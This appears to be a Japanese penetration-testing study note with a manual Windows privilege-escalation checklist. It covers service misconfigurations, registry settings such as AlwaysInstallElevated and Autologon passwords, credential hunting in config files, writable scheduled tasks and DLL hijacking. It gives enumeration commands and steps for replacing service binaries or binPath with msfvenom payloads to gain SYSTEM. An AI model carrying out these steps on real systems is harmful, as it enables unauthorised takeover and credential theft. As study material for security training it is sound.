# Windows権限昇格、調査フレームワーク
以下はwinpeasを使わずに、手動で同じ調査をしていく内容をまとめる

## 0. 最低限の情報
```bat
whoami
systeminfo
tasklist
tasklist /v
```

## 1. 権限トークン

```bat
whoami /priv
whoami /groups
```

### 注意してみるポイント
`SeImpersonate` がついてる(`SeAssignPrimaryPrivilege` があると尚可)場合、potatoのベクトルを検討できる。

### 良い結果なら次のアクション
```bash
ors search query potato
```

## 2. サービスの設定ミス

### 2-1 Unquoted Service Path(引用符なしパス)

```bat
:: サードパーティーのサービスの抽出
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\\"

:: さらに""で囲まれていないあいまいなパスだけ抽出
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\\" | findstr /i /v """
```

#### 注意して見るポイント
- パスにスペースを含むのに " で囲まれていないもの（例：C:\Program Files\...\x.exe）
- その場合 `Windowsは C:\Program.exe` → `C:\Program Files\x.exe` の順に探す＝手前に同名exeを置ければ乗っ取れる

#### 良い結果なら次のアクション
- 割り込みたい場所（例 C:\）に書き込めるか icacls "C:\" で確認
- 書けて、かつサービス再起動できるなら、そこにペイロードexeを配置
- ※再起動できない場合は発火待ちになる（今回の実機と同じ壁）

### 2-2 バイナリ/フォルダの書き込み権限

#### STEP1: 稼働サービスの確認(サードパーティー)

```bat
wmic service get name,pathname,startname | findstr /i /v "C:\Windows"
```

##### 注意して見るポイント
- C:\Windows 外＝独自導入されたサービスに絞る（標準サービスはノイズ）
- pathname（実行される実体）と startname（動作アカウント）の2列を必ず見る

#### STEP2: 狙いを絞る(LocalSystem優先)
##### 注意して見るポイント
- startname が LocalSystem（＝SYSTEM） のものを最優先
- 理由：乗っ取れれば一気にSYSTEM昇格につながるから
  
#### STEP3：STEP2のバイナリ／フォルダの権限を確認
```bat
icacls "C:\Path\To\service.exe"     :: 実行ファイル本体
icacls "C:\Path\To\folder\"         :: 置いてあるフォルダも
```

##### 注意して見るポイント
- 自分に該当する主体に書き込み系の権限が付くか：
  - (F) = Full control、(M) = Modify、(W) = Write
- または所属グループ BUILTIN\Users / Everyone / Authenticated Usersなど
- (RX)（読み取り＋実行）だけなら書けない＝ハズレ
- 本体が (RX) でも、フォルダ側に書ければ `差し替え`/ `DLL差し込み` が効くことがある → フォルダも必ず見る
    
### 良い結果（書き込み可能）なら次のアクション

1. ここで喜ばない。「書ける」は3条件のうち1つ目に過ぎない
2. すぐ 2-3（発火＝再起動 or reconfigure できるか）を確認
```bat
:: SU/BU/AU に WP(stop)/RP(start)/DC(変更) があるか
sc sdshow <サービス名>
 ```
3. 3条件が揃ったら（書ける × LocalSystem × 発火できる）：
 - 元バイナリをバックアップ（copy service.exe service.exe.bak）
 - 自分のペイロード（msfvenom 製 exe、アーキはx86）を同名で配置
 - リスナー起動 → サービス再起動で発火 → SYSTEM

### 2-3 サービス設定変更権限（reconfigure）の確認 / 発火可否(手動)

#### STEP1：サービスの現在設定を確認
```bat
::サービスの概要を確認
sc qc <上記で列挙したサービス名>
例: sc qc zFTPSvc
```

#### STEP2: 自分がこのサービスを制御できるか(DACL確認)
```bat
::変更できるか確認
sc sdshow zftpsvc
```

#### 注意して見るポイント
- 自分の主体（SU/BU/AU）に RP/WP/DC のいずれかが有るか
- 参照系（CC=query config, LC=query status, RC=read 等）だけなら発火できない＝ハズレ
- SDDLの読み方の詳細は以下を参照
```bash
ors search query dacl
```

#### 良い結果なら次のアクション

- パターン1: DC（SERVICE_CHANGE_CONFIG）がある
  
  ★ binPath自体を書き換えられる（バイナリ差し替え不要）
  ```
  sc config <サービス名> binpath= "C:\path\to\payload.exe"
  sc stop <サービス名> & sc start <サービス名>   :: WP/RPもあれば
  ```
  - ＝実行内容をペイロードに差し替えて発火 → SYSTEM
  - （binpath= の後のスペース必須に注意）
  
- パターン2: WP+RP（stop/start）がある（＝2-2でバイナリが書ける前提）
  
  ★ バイナリを差し替えてから再起動
  ```bat
  sc stop <サービス名>
  :: ここでバイナリを差し替え
  sc start <サービス名>
  ```
  - ＝差し替えた実体をSYSTEMで起動 → SYSTEM

## 3. レジストリ

### 3-1 AlwaysInstallElevated
  
```bat
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

#### 注意して見るポイント
- HKLM と HKCU の両方が 0x1 のときだけ有効。片方だけ、または 0x0は無効（＝ノイズ）
- キー自体が存在しない (ERROR: ... unable to find) 場合も無効

#### 良い結果（両方 0x1）なら次のアクション
- 悪意ある .msi を用意し、msiexec で実行 → SYSTEM でインストール処理が走る型
- 「MSIの中身に何を仕込むか」「どう実行するか」は自分で組み立ててみる

### 3-2 Autologon / 保存された資格情報
    
```bat
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

#### 注意して見るポイント
- `DefaultUserName` / `DefaultPassword` / `DefaultDomainName` / `AutoAdminLogon` の値
- `DefaultPassword`  に平文が入っていたら大当たり
#### 良い結果なら次のアクション
- 出てきたユーザー名/パスワードで より高権限ユーザーへ横移動（RDP / WinRM / runas / psexec 等）
- そのユーザーが Administrators かを確認 → 昇格につながるか判断

（余裕があれば PuTTY/VNC/SNMP など他の保存資格の定番キーも）

```bat
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
reg query "HKLM\SOFTWARE\RealVNC\WinVNC4" /v password
```

### 3-3 Autorun

```bat
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce
```

#### 注意して見るポイント
- 登録されている 実行ファイルのパス
- そのバイナリ/フォルダに 自分が書き込めるか（icacls で確認）
#### 良い結果（書き込み可能）なら次のアクション
- そのバイナリを自分のペイロードで置換 → 高権限ユーザーがログオン/起動時に発火(要トリガー、時間がかかる型なので優先度は低め)

## 4. 資格情報ハント（手動）
  
### 4-1 設定ファイル内の平文パスワード

```bat
:: ドライブ全体からファイル名で当たりを探す。どっちも同じ
dir /s /b C:\*.config 2>nul
where /r C:\ *.config 2>nul
```
  
```bat
:: ファイル中身をキーワード横断検索（再帰・行番号付き）
findstr /si /n "password" C:\*.config C:\*.xml C:\*.ini C:\*.txt C:\*.php
findstr /si /n "pwd passwd connectionString" C:\*.*
```

#### 注意して見るポイント
- password= / pwd= / connectionString= の右側に平文が入っていないか
- DB接続文字列（Server=...;Uid=...;Pwd=...）は特に狙い目
- .config .xml .ini .php .inc あたりが定番

#### 良い結果（平文パス発見）なら次のアクション
- まず DB管理者パスワードの使い回しを疑う →
  OSユーザー（Administrator等）で通らないか試す
- MySQL(wamp)なら mysql -u root -p<pass> でDB内 mysql.user のハッシュを漁る →
  cracKing → 横移動

## 5. スケジュールタスク（手動）
  
### 5-1 タスクの列挙
  
```bat
:: 詳細一覧（一番情報量が多い）
:: Microsoft標準タスク（\Microsoft\Windows\...）は基本ノイズ。サードパーティ独自パス（例：C:\... 直下のスクリプトやexe）に注目
schtasks /query /fo LIST /v 
```
    
#### 注意して見るポイント
- Run As User（実行ユーザー）が SYSTEM / Administrator など高権限 のタスク
- Task To Run（実行される中身）のパス ← ここが本命
- Microsoft標準タスク（\Microsoft\Windows\...）は基本ノイズ。サードパーティ独自パス（例：C:\... 直下のスクリプトやexe）に注目
  
### 5-2 実行対象への書き込み権限チェック

```bat
:: 5-1で見つけた「Task To Run」のパスに対して
icacls "C:\Path\To\task_binary.exe_or_script"

:: フォルダ側も確認
icacls "C:\Path\To\Folder"
```

#### 注意して見るポイント
- 自分（<自分のユーザー名> / Users / Everyone / Authenticated Users）に (F) (M) (W) が付いているか
- バイナリ本体が書けなくても、置いてあるフォルダに書ければ差し替え/DLL差し込みが効くことがある
- 拡張子が .bat .ps1 .vbs などスクリプト系だと書き換えが特に容易
    
### 良い結果（高権限タスク × 書き込み可能）なら次のアクション
1. その 実行対象を自分のペイロードで置換（またはスクリプトに1行追記）
2. タスクの発火を待つ / 可能ならトリガー
   - schtasks /run /tn "<TaskName>" で自分で走らせられる場合もある（権限次第）
 3. 高権限（SYSTEM等）でペイロード実行 → 昇格

## 6. 書き込み可能パス / DLL ハイジャック(手動)
 
### 6-1 PATH上の書き込み可能ディレクトリ

```bat
:: まず現在のPATHを確認
echo %PATH%
```

```bat
  :: PATH内の各ディレクトリに自分が書けるか（1つずつicaclsで確認）
  icacls "C:\wamp\bin\php\php5.x.x"
  icacls "C:\Windows\system32"
  :: …PATHに並ぶディレクトリを順にチェック
```

#### 注意して見るポイント
- 自分（<自分のユーザー名> / Users / Everyone / Authenticated Users / BUILTIN\Users）に (F) (M) (W) が付くディレクトリ
- 特に wamp/PHP/Apache配下のような、標準の C:\Windows 以外のパスが狙い目

#### 良い結果（書き込み可能ディレクトリ発見）なら次のアクション
- そのディレクトリが 高権限プロセスの検索対象なら、悪意あるDLL/exeを置いて実行させる（下の6-2につながる）

### 6-2 サービス/アプリが読むDLLを差し込めるか(DLLハイジャック)
 
```bat
:: サードパーティサービスの実行ファイルを確認（2で列挙済みのもの）
wmic service get name,pathname,startname | findstr /i /v "C:\Windows"
```

```bat
:: そのサービスのフォルダに書き込めるか
icacls "C:\Path\To\thirdparty\"
```

#### 注意して見るポイント
- サービス/アプリが起動時に読むDLLが「フルパス指定されていない」場合、**検索順（DLL Search Order）**の早い場所に同名DLLを置くと拾わせられる
  - 特に サービスの実行フォルダや PATH上の書き込み可能ディレクトリ に置けるか
  - 「存在しないDLLを探しに行く（Missing DLL）」挙動があれば、そこが差し込みポイント

#### 良い結果なら次のアクション
- 同名の悪意DLL（msfvenom -f dll 等）を配置 → サービス再起動/OS再起動で高権限実行
- サービスを自分で再起動できるか（sc stop/start の権限）も併せて確認
    

## Tag
msi,win,runas,potato,reg,DefaultUser,DefaultPassword,icacls,task,sch,dll,ハイジャック,winpeas,wmic,権限,priv
